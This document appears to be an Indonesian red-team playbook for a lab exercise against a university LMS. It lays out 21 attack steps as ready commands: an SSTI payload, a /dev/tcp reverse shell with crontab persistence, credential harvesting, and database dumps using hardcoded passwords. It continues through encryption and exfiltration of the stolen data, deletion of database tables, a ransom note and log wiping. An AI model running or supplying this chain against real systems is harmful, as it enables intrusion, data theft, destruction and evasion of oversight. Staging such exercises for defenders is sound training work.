# Panduan 01: Sudut Pandang Penyerang (Red Team)

> Kerangka urutan 21 langkah serangan yang sudah disinkronkan dengan **[02-soc.md](02-soc.md)**. Siap dilengkapi narasi detail oleh PIC Red Team.

| # | Fase | Serangan | Command / Payload |
|---|---|---|---|
| 01 | 1 (Recon) | **Port Scanning (Nmap)** | `nmap -sV -sC 192.168.43.159` |
| 02 | 1 (Recon) | **Technology Fingerprinting (WhatWeb)** | `whatweb -v http://192.168.43.159` |
| 03 | 1 (Recon) | **Web Vulnerability Scanning (Nikto)** | `nikto -h http://192.168.43.159` |
| 04 | 1 (Recon) | **Directory Brute-Force (Gobuster)** | `gobuster dir -u http://192.168.43.159 -w /usr/share/wordlists/dirb/common.txt` |
| 05 | 1 (Recon) | **API Endpoint Enumeration (ffuf)** | `ffuf -u http://192.168.43.159/api/method/lms.lms.api.FUZZ -w lms_methods.txt` |
| 06 | 1 (Recon) | **Information Disclosure (Kebocoran Endpoint API LMS)** | `curl -s http://192.168.43.159/api/method/lms.lms.api.get_lms_settings` |
| 07 | 3 (Delivery) | **Initial Access - Login Akun Mahasiswa (Kredensial Bocor)** | `POST http://192.168.43.159/api/method/login (adi.munawir231027@student... / Mahasiswa123!)` |
| 08 | 4A (BAC) | **Broken Access Control / BAC (Mass Assignment & Role Escalation)** | `fetch("http://192.168.43.159/api/method/lms.lms.api.update_profile_settings", {method:"POST", body:'{"settings":"{\"roles\":[\"Instructor\"]}"}'})` |
| 09 | 4B (SSTI) | **Server-Side Template Injection / SSTI (Jinja2)** | `Payload {{7*7}} & {% set x=self._TemplateReference__context...Popen(...) %} di Laporan Akademik (Generate PDF)` |
| 10 | 4B (RCE) | **Reverse Shell & Remote Code Execution (RCE)** | `bash -i >& /dev/tcp/10.10.0.5/4444 0>&1` |
| 11 | 5 (Install) | **Post-Exploitation System Enumeration (Internal Recon)** | `whoami; id; hostname; uname -a` |
| 12 | 5 (Install) | **Credential Harvesting (Pembacaan site_config.json)** | `cat ~/frappe-bench/sites/lms.localhost/site_config.json` |
| 13 | 5 (Install) | **Persistence via Crontab** | `echo "* * * * * bash -i >& /dev/tcp/10.10.0.5/4444 0>&1" \| crontab -` |
| 14 | 6 (Lateral) | **MariaDB Enumeration & Credential Dump (tabUser / __Auth)** | `mysql -h mariadb -u _52200cc50a88a5e9 -pLpjhd1ntrNjRN28e _52200cc50a88a5e9 -e "SHOW TABLES; SELECT name, email FROM tabUser; SELECT * FROM __Auth;"` |
| 15 | 6 (Lateral) | **Lateral Movement & Dump PostgreSQL SkyLearn (10.10.0.3)** | `PGPASSWORD='SkyL3arn@ppP4ss' psql -h 10.10.0.3 -U skylearn_app -d skylearn_corp -c "\dt" && pg_dump -h 10.10.0.3 -U skylearn_app skylearn_corp > /tmp/loot_skylearn_full.sql` |
| 16 | 7 (Impact) | **Data Staging & Archiving di /tmp** | `tar czf /tmp/loot_all.tar.gz -C /tmp loot_mariadb.txt loot_skylearn_full.sql loot_mahasiswa.csv loot_nilai.csv` |
| 17 | 7 (Impact) | **Simulasi Ransomware - Enkripsi Data (OpenSSL AES-256)** | `openssl enc -aes-256-cbc -salt -pbkdf2 -in /tmp/loot_all.tar.gz -out /tmp/loot_encrypted.bin -pass pass:Str0ngP@ssw0rd2026` |
| 18 | 7 (Exfil) | **Data Exfiltration (Eksfiltrasi Data Terenkripsi)** | `cat /tmp/loot_encrypted.bin > /dev/tcp/10.10.0.5/5555` |
| 19 | 7 (Impact) | **Database Destruction (TRUNCATE PostgreSQL & DELETE MariaDB)** | `TRUNCATE mahasiswa, nilai_akademik, dosen CASCADE; / DELETE FROM tabUser WHERE name != 'Administrator';` |
| 20 | 7 (Impact) | **Pembuatan Ransom Note (RANSOM_NOTE.txt)** | `cat > /tmp/RANSOM_NOTE.txt <<'EOF' ... YOUR DATA HAS BEEN ENCRYPTED ... EOF` |
| 21 | 7 (Evasion) | **Anti-Forensics / Cover Tracks (Hapus Jejak & Log)** | `history -c; export HISTFILE=/dev/null; > ~/frappe-bench/logs/worker.log; rm -f /tmp/loot_*; crontab -r` |
